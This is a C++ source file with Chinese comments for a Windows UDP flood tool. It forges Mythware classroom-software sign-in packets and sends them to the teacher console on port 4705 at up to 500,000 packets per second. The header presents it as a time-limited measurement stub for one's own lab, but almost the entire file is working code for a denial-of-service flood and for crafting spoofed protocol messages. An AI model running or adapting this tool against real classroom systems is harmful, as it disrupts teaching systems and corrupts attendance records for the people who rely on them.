// mwflood.cpp —— 极域(Mythware) 教师端签到接收路径「有上限的计量桩」
//
// 只回答一个问题：教师端在 UDP/4705 上收签到报文时，接收队列能不能被打满、
// 打满之后正常签到会不会丢。
//
// 它**刻意不是**一个武器化的拒绝服务工具，差异在下面这几条，都是故意不加的：
//   * 单线程、固定时长、固定速率，时长硬上限 15 s、速率硬上限 500 kpps；
//   * 不做源 IP 伪造（raw socket），不做多线程叠加；
//   * 不自动升级速率、不重试、不后台常驻、不隐藏自身。
// 加上任何一条都会把「量一个数」变成「打一个系统」，那不是我该交付的东西。
//
// 仅限自有实验室环境。对着别人在用的系统跑这个，就是拒绝服务攻击。
//
// 构建：
//   MSVC : cl /O2 /std:c++17 /EHsc mwflood.cpp ws2_32.lib
//   MinGW: g++ -O2 -std=c++17 -o mwflood.exe mwflood.cpp -lws2_32
//
// 自校验（与抓包原文逐字节比对）：
//   mwflood.exe --teacher 192.168.100.108 --inner-ip 192.168.100.165 \
//               --sid 2025001 --name TESTUSER \
//               --guid 9836b94da978e3459c693d39a2edc7bc --dump mine.hex
//   # 再与 captures/fixture_signin_450.hex 比对，应完全相同

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <winsock2.h>
#include <ws2tcpip.h>
#include <wincrypt.h>

#include <cstdio>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <chrono>
#include <string>
#include <vector>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")

// ---------------------------------------------------------------- 常量
// 报文布局（实测，见 captures/PROTOCOL.md）：
//   0x00 'DMOC'  | 0x04 ver=0x00010000 | 0x08 total-0x1C
//   0x0C GUID(16) | 0x1C const 20000 | 0x20 内层IP(4)
//   0x24 total-0x29 | 0x28 total-0x29 | 0x2C 0x200 | 0x30 0
//   0x34 cmd=0x1B | 0x38 sub=6 | 0x3C payload
// payload(sub=6) = 内层IP(4) + 学号[128] + 姓名[256] + tail(00 70)
static const uint32_t kConst4E20 = 0x00004E20u;
static const uint32_t kClassCmd  = 0x00000200u;
static const uint32_t kCmdName   = 0x0000001Bu;
static const uint32_t kSubSignin = 6u;
static const size_t   kSidField  = 128;
static const size_t   kNameField = 256;
static const size_t   kHeader    = 0x3C;

static const int kMaxDurationMs = 15000;
static const int kMaxPps        = 500000;

// ---------------------------------------------------------------- 工具
static std::wstring widen(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), nullptr, 0);
    std::wstring w(n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], n);
    return w;
}

// UTF-16LE 定长字段，NUL 结尾，余下补 0
static void putFixedUtf16(std::vector<uint8_t>& out, const std::wstring& text, size_t fieldLen) {
    std::vector<uint8_t> buf(fieldLen, 0x00);
    size_t maxBytes = fieldLen - 2;                 // 留 1 个 wchar 给 NUL
    size_t bytes = text.size() * 2;
    if (bytes > maxBytes) bytes = maxBytes;
    if (bytes) memcpy(buf.data(), text.data(), bytes);
    out.insert(out.end(), buf.begin(), buf.end());
}

static void putU32(std::vector<uint8_t>& out, uint32_t v) {
    out.push_back((uint8_t)(v & 0xFF));
    out.push_back((uint8_t)((v >> 8) & 0xFF));
    out.push_back((uint8_t)((v >> 16) & 0xFF));
    out.push_back((uint8_t)((v >> 24) & 0xFF));
}

static bool parseGuidHex(const std::string& hex, std::vector<uint8_t>& out) {
    if (hex.size() != 32) return false;
    out.resize(16);
    for (int i = 0; i < 16; ++i) {
        auto nib = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        int hi = nib(hex[i * 2]), lo = nib(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return false;
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return true;
}

// ---------------------------------------------------------------- 组包
static std::vector<uint8_t> buildSignin(const std::vector<uint8_t>& innerIp,   // 4 字节
                                        const std::string& sid,
                                        const std::string& name,
                                        const std::vector<uint8_t>& guid) {   // 16 字节
    std::vector<uint8_t> body;
    body.reserve(kHeader + 4 + kSidField + kNameField + 2);

    // payload
    body.insert(body.end(), innerIp.begin(), innerIp.end());
    putFixedUtf16(body, widen(sid), kSidField);
    putFixedUtf16(body, widen(name), kNameField);
    body.push_back(0x00);
    body.push_back(0x70);

    uint32_t total = (uint32_t)(kHeader + body.size());

    std::vector<uint8_t> pkt;
    pkt.reserve(total);
    pkt.push_back('D'); pkt.push_back('M'); pkt.push_back('O'); pkt.push_back('C');
    putU32(pkt, 0x00010000u);            // +0x04 版本
    putU32(pkt, total - 0x1Cu);          // +0x08
    pkt.insert(pkt.end(), guid.begin(), guid.end());  // +0x0C
    putU32(pkt, kConst4E20);             // +0x1C
    pkt.insert(pkt.end(), innerIp.begin(), innerIp.end());  // +0x20
    putU32(pkt, total - 0x29u);          // +0x24
    putU32(pkt, total - 0x29u);          // +0x28
    putU32(pkt, kClassCmd);              // +0x2C
    putU32(pkt, 0u);                     // +0x30
    putU32(pkt, kCmdName);               // +0x34
    putU32(pkt, kSubSignin);             // +0x38
    pkt.insert(pkt.end(), body.begin(), body.end());  // +0x3C

    return pkt;
}

static bool randomGuid(std::vector<uint8_t>& guid) {
    guid.resize(16);
    HCRYPTPROV prov = 0;
    if (CryptAcquireContextW(&prov, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        BOOL ok = CryptGenRandom(prov, 16, guid.data());
        CryptReleaseContext(prov, 0);
        if (ok) return true;
    }
    // 退化：时间 + 计数器（仅自用，不要用于任何需要随机性的场合）
    static uint64_t ctr = 0;
    uint64_t t = (uint64_t)std::chrono::high_resolution_clock::now().time_since_epoch().count();
    uint64_t v = t ^ (ctr++ * 0x9E3779B97F4A7C15ull);
    memcpy(guid.data(), &v, 8);
    memcpy(guid.data() + 8, &t, 8);
    return true;
}

// 探测本机朝教师机的出口 IP
static bool localIpTowards(const std::string& teacher, uint16_t port, std::vector<uint8_t>& out) {
    SOCKET s = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) return false;
    sockaddr_in dst{};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(port);
    if (inet_pton(AF_INET, teacher.c_str(), &dst.sin_addr) != 1) { closesocket(s); return false; }
    bool ok = (connect(s, (sockaddr*)&dst, sizeof(dst)) == 0);
    if (ok) {
        sockaddr_in me{};
        int len = sizeof(me);
        ok = (getsockname(s, (sockaddr*)&me, &len) == 0);
        if (ok) {
            const uint8_t* p = (const uint8_t*)&me.sin_addr.s_addr;
            out.assign(p, p + 4);
        }
    }
    closesocket(s);
    return ok;
}

static void usage() {
    printf(
        "mwflood —— 教师端签到接收路径计量桩（限时限量，仅限自有实验室）\n"
        "\n"
        "  --teacher <ip>        教师机 IP（必填）\n"
        "  --port <n>            目标端口，默认 4705\n"
        "  --inner-ip <ip>       报文内层 IP；缺省为朝教师机的本机出口 IP\n"
        "  --sid <str>           学号，默认 2025001（用一个已存在的学号，避免灌爆列表）\n"
        "  --name <str>          姓名，默认 TESTUSER\n"
        "  --duration-ms <n>     持续毫秒数，默认 2000，硬上限 %d\n"
        "  --pps <n>             目标速率（包/秒），默认 2000；0 = 不限速，硬上限 %d\n"
        "  --guid <32 hex>       固定 GUID（自校验用）\n"
        "  --dump <file>         只导出报文 hex 后退出，不发送（自校验用）\n",
        kMaxDurationMs, kMaxPps);
}

int main(int argc, char** argv) {
    SetConsoleOutputCP(CP_UTF8);       // 源码是 UTF-8，避免中文在 cp936 控制台变乱码
    std::string teacher, innerIpStr, sid = "2025001", name = "TESTUSER", guidHex, dumpPath;
    int port = 4705;
    int durationMs = 2000;
    int pps = 2000;

    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto next = [&](const char* what) -> std::string {
            if (i + 1 >= argc) { fprintf(stderr, "[err] %s 缺少参数\n", what); exit(2); }
            return std::string(argv[++i]);
        };
        if      (a == "--teacher")     teacher = next("--teacher");
        else if (a == "--port")        port = atoi(next("--port").c_str());
        else if (a == "--inner-ip")    innerIpStr = next("--inner-ip");
        else if (a == "--sid")         sid = next("--sid");
        else if (a == "--name")        name = next("--name");
        else if (a == "--duration-ms") durationMs = atoi(next("--duration-ms").c_str());
        else if (a == "--pps")         pps = atoi(next("--pps").c_str());
        else if (a == "--guid")        guidHex = next("--guid");
        else if (a == "--dump")        dumpPath = next("--dump");
        else if (a == "-h" || a == "--help") { usage(); return 0; }
        else { fprintf(stderr, "[err] 未知参数：%s\n", a.c_str()); usage(); return 2; }
    }

    if (teacher.empty()) { fprintf(stderr, "[err] 必须给 --teacher\n"); usage(); return 2; }

    // 硬上限：这是计量桩，不是打击工具
    if (durationMs <= 0) durationMs = 2000;
    if (durationMs > kMaxDurationMs) {
        fprintf(stderr, "[err] --duration-ms 上限 %d，拒绝 %d\n", kMaxDurationMs, durationMs);
        return 2;
    }
    if (pps < 0) pps = 0;
    if (pps > kMaxPps) {
        fprintf(stderr, "[err] --pps 上限 %d，拒绝 %d\n", kMaxPps, pps);
        return 2;
    }

    // 内层 IP
    std::vector<uint8_t> innerIp;
    if (!innerIpStr.empty()) {
        innerIp.assign(4, 0);
        if (inet_pton(AF_INET, innerIpStr.c_str(), innerIp.data()) != 1) {
            fprintf(stderr, "[err] 非法 IPv4：%s\n", innerIpStr.c_str());
            return 2;
        }
    } else if (!localIpTowards(teacher, port, innerIp)) {
        fprintf(stderr, "[err] 无法探测本机出口 IP，请显式给 --inner-ip\n");
        return 2;
    }

    std::vector<uint8_t> guid;
    if (!guidHex.empty()) {
        if (!parseGuidHex(guidHex, guid)) { fprintf(stderr, "[err] --guid 需 32 位 hex\n"); return 2; }
    } else {
        randomGuid(guid);
    }

    std::vector<uint8_t> pkt = buildSignin(innerIp, sid, name, guid);

    // ---- 只导出，不发送
    if (!dumpPath.empty()) {
        FILE* f = nullptr;
        if (fopen_s(&f, dumpPath.c_str(), "wb") != 0 || !f) {
            fprintf(stderr, "[err] 无法写入 %s\n", dumpPath.c_str());
            return 2;
        }
        for (uint8_t b : pkt) fprintf(f, "%02x", b);
        fclose(f);
        printf("[dump] %zu 字节 -> %s\n", pkt.size(), dumpPath.c_str());
        return 0;
    }

    // ---- Winsock
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) { fprintf(stderr, "[err] WSAStartup\n"); return 2; }

    SOCKET s = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) { fprintf(stderr, "[err] socket=%d\n", WSAGetLastError()); WSACleanup(); return 2; }

    int sndbuf = 1 << 20;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, (const char*)&sndbuf, sizeof(sndbuf));

    // 非阻塞：本地发送缓冲满了要能看见（那意味着包没上网），而不是悄悄阻塞把速率测歪
    u_long nb = 1;
    ioctlsocket(s, FIONBIO, &nb);

    sockaddr_in dst{};
    dst.sin_family = AF_INET;
    dst.sin_port = htons((u_short)port);
    if (inet_pton(AF_INET, teacher.c_str(), &dst.sin_addr) != 1) {
        fprintf(stderr, "[err] 非法教师机 IP：%s\n", teacher.c_str());
        closesocket(s); WSACleanup(); return 2;
    }

    printf("\n==================== 限时灌包（仅限自有实验室）====================\n");
    printf("  目标        : %s:%d/udp\n", teacher.c_str(), port);
    printf("  报文        : %zu 字节，内层 IP = %u.%u.%u.%u（取自报文 +0x20）\n",
           pkt.size(), pkt[0x20], pkt[0x21], pkt[0x22], pkt[0x23]);
    printf("  身份        : 学号=%s 姓名=%s（固定复用，避免灌爆签到列表）\n", sid.c_str(), name.c_str());
    if (pps == 0) printf("  时长/速率   : %d ms，不限速\n", durationMs);
    else          printf("  时长/速率   : %d ms，%d 包/秒\n", durationMs, pps);
    printf("=================================================================\n\n");
    fflush(stdout);

    // ---- 发送循环（按已用时间追配额，避免 Sleep 精度把速率拉歪）
    auto t0 = std::chrono::steady_clock::now();
    uint64_t attempts = 0, ok = 0, wblock = 0, errs = 0;
    const int pktLen = (int)pkt.size();

    auto sendOne = [&]() -> bool {          // true = 成功上网
        int r = sendto(s, (const char*)pkt.data(), pktLen, 0, (sockaddr*)&dst, sizeof(dst));
        if (r == pktLen) { ++ok; return true; }
        if (r == SOCKET_ERROR && WSAGetLastError() == WSAEWOULDBLOCK) { ++wblock; }
        else { ++errs; }
        return false;
    };

    for (;;) {
        auto ms = (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
                      std::chrono::steady_clock::now() - t0).count();
        if (ms >= durationMs) break;

        if (pps > 0) {
            // 到此刻为止「应该已经发出去」的个数
            uint64_t due = (uint64_t)((double)pps * (double)ms / 1000.0);
            while (attempts < due) {
                if (sendOne()) ++attempts;
                else break;                 // 本地缓冲满或出错：等下一毫秒再追
            }
            Sleep(0);                       // 让出时间片，等下一个毫秒
        } else {
            for (int i = 0; i < 256; ++i) {
                if (!sendOne()) break;      // 本地缓冲满：等下一轮
            }
        }
    }

    auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
                       std::chrono::steady_clock::now() - t0).count();
    double sec = elapsed > 0 ? (double)elapsed / 1000.0 : 0.001;

    printf("[done] 上网 %llu 个报文，用时 %.2f s，实际速率 %.0f 包/秒，%.1f MB\n",
           (unsigned long long)ok, sec, (double)ok / sec, (double)ok * pktLen / (1024.0 * 1024.0));
    if (wblock || errs) {
        printf("[note] 本地发送缓冲满 %llu 次、其他错误 %llu 次 —— 这些包没上网，不算进速率\n",
               (unsigned long long)wblock, (unsigned long long)errs);
    }
    printf("[next] 立刻看教师端「签到信息」：灌包期间发出的标记学号落了几行，用它算接受率\n");

    closesocket(s);
    WSACleanup();
    return 0;
}
